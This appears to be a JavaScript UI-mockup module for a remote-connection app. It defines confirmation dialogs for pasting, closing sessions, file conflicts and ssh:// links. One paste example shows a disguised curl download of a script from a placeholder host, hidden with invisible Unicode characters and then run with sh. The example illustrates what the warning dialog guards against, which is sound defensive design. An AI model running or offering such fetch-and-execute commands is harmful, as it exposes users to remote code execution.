// I1: what is asked before a paste, over a file that is there, before closing, and for a link.
import { badge, btn, btns, card, check, cols, field, gap, group, icon, item, message, question, row, scrollbar, seg, sheet, small, sp, two, tag } from "../kit/kit.mjs";

const q = (o, ...x) => question({ shadow: false, ...o }, ...x);
const P = (s) => `<div class="body s">${s}</div>`;
const code = (lines, bar) => `<div class="card m13 t" data-scroll style="position:relative;margin:14px 0 16px;padding:11px 15px;height:${Math.min(lines.length, 12) * 18 + (bar ? 13 : 24)}px;overflow:hidden;white-space:pre">${lines.join("\n")}${bar ? scrollbar(4, 190) : ""}</div>`;
const odd = (s) => `<span class="odd">${s}</span>`;
const script = ["cd /srv/app", "git fetch --tags origin", "git switch --detach v2026.12", "npm ci --omit=dev", "npm run build", "sudo systemctl stop app", "cp -a dist /srv/www/app.new", "mv /srv/www/app /srv/www/app.old", "mv /srv/www/app.new /srv/www/app", "sudo systemctl start app", "systemctl is-active app", "curl -fsS http://127.0.0.1:8080/health", "rm -r /srv/www/app.old", "logout"];
const file = (from, size, date, newer) => `<div class="card grow" style="padding:11px 15px"><div class="row" style="gap:8px;margin-bottom:6px"><span class="small m grow">${from}</span>${newer ? tag("Newer", "new") : ""}</div><div class="ui-strong t">${size}</div><div class="small s">${date}</div></div>`;
const open = (b, name, about) => `<div class="row" style="gap:8px;padding:6px 0">${badge(b)}<span class="ui t">${name}</span><span class="small m">${about}</span></div>`;
const link = (known) => q({ w: 540, title: "A link wants to open a connection", ic: "link" }, P("Something outside Asya Connect asked for this. Connect only if you expected it."), gap(16),
  `<div class="row" style="align-items:flex-start;gap:12px"><div style="width:104px">${group("Protocol", field({ v: "SSH", list: true }))}</div><div class="grow">${group("Host", field({ v: known ? "web-01.example.internal" : "build-07.example.internal" }))}</div><div style="width:72px">${group("Port", field({ v: "22" }))}</div></div>`, gap(14), group("User", field({ v: "deploy" })),
  known ? `<div class="row" style="gap:8px;margin-top:16px"><span class="acc">${icon("info")}</span><span class="ui s grow">You have web-01 for this address.</span></div>` : `<div class="row small warn" style="gap:8px;margin-top:16px">${icon("tri", { size: 14 })}The link held a password. It was ignored.</div>`,
  btns([btn("Save as a connection…", { kind: "plain flush" }), sp, btn("Cancel", { focus: true }), ...(known ? [btn("Connect"), btn("Open web-01", { kind: "accent" })] : [btn("Connect")])]));
const msg = (t) => message(t, [], { style: "box-shadow:none" });

export default sheet("Questions of a session", "What is asked before something happens that can't be taken back. Cancel has the focus.", cols([
  item("Pasting several lines", q({ w: 640, title: "Paste 14 lines into web-01?" }, P("Each line runs as soon as it is pasted."), code(script, true), check(false, "Join into one line"), btns([btn("Don't ask about several lines again", { kind: "plain flush", style: "color:var(--accent)" }), sp, btn("Cancel", { focus: true }), btn("Paste", { kind: "accent" })]))),
  item("Pasting what can't be seen: always asked", q({ w: 640, title: "Paste 2 lines into web-01?" }, P("It holds characters you can't see. They are marked."), code([`curl -fsS https://example.com/setup${odd("U+202E")}hs.nur -o run${odd("U+200B")}.sh`, "sh run.sh"]), check(false, "Join into one line"), btns([sp, btn("Cancel", { focus: true }), btn("Paste", { kind: "accent" })]))),
], [
  item("The other reasons, in the same place", card(["It is longer than 5 KiB.", "Part of it was hidden where you copied it. It is marked.", "Control characters were taken out."].map((s, n) => `<div class="body s" style="${n ? "margin-top:8px" : ""}">${s}</div>`), { style: "width:500px" })),
  item("Closing the window", q({ w: 500, title: "Close Asya Connect?" }, P("3 sessions are open and 1 file is being sent."), `<div style="margin:12px 0 16px">${open("SSH", "web-01", "sending release-2026.12.tar.gz")}${open("SSH", "db-primary", "")}${open("RDP", "win-jump", "")}</div>`, check(false, "Don't ask again"), btns([sp, btn("Cancel", { focus: true }), btn("Close all", { kind: "accent" })]))),
  item("The same with more than five", card([open("SSH", "web-01", ""), open("SSH", "web-02", ""), open("SSH", "db-primary", ""), open("RDP", "win-jump", ""), open("VNC", "kiosk-lobby", ""), small("and 2 more", { style: "padding-top:6px" })], { style: "width:500px" })),
  item("Closing one tab, only while a file is sent or a tunnel is in use", q({ w: 500, title: "Stop sending release-2026.12.tar.gz?" }, P("212 of 480 MB are on web-01."), btns([sp, btn("Keep sending", { focus: true }), btn("Stop and close")]))),
]), cols([
  item("A file is already there, downloading", q({ w: 560, title: "report.pdf is already in Downloads" }, row([file("There now", "1.8 MB", "18 December 2026, 16:20"), file("From web-01", "2.1 MB", "2 January 2027, 09:48", true)], { gap: 12, style: "margin-bottom:16px;align-items:stretch" }), check(false, "Do the same for the other 11"), btns([btn("Skip it"), sp, btn("Replace", { kind: "neg" }), btn("Keep both", { kind: "accent", focus: true })]))),
  item("The same, uploading", q({ w: 560, title: "report.pdf is already on web-01" }, row([file("Already on web-01", "2.1 MB", "2 January 2027, 09:48", true), file("From this computer", "1.8 MB", "18 December 2026, 16:20")], { gap: 12, style: "margin-bottom:16px;align-items:stretch" }), check(false, "Do the same for the other 11"), btns([btn("Skip it"), sp, btn("Replace", { kind: "neg" }), btn("Keep both", { kind: "accent", focus: true })]))),
  item("A link that is none, and too many at once", [msg("That link isn't a connection Asya Connect understands."), gap(8), msg("Too many links at once. The last one was not opened.")]),
], [
  item("An ssh://, rdp:// or vnc:// link", link(false)),
  item("A link to a connection you have", link(true)),
]));
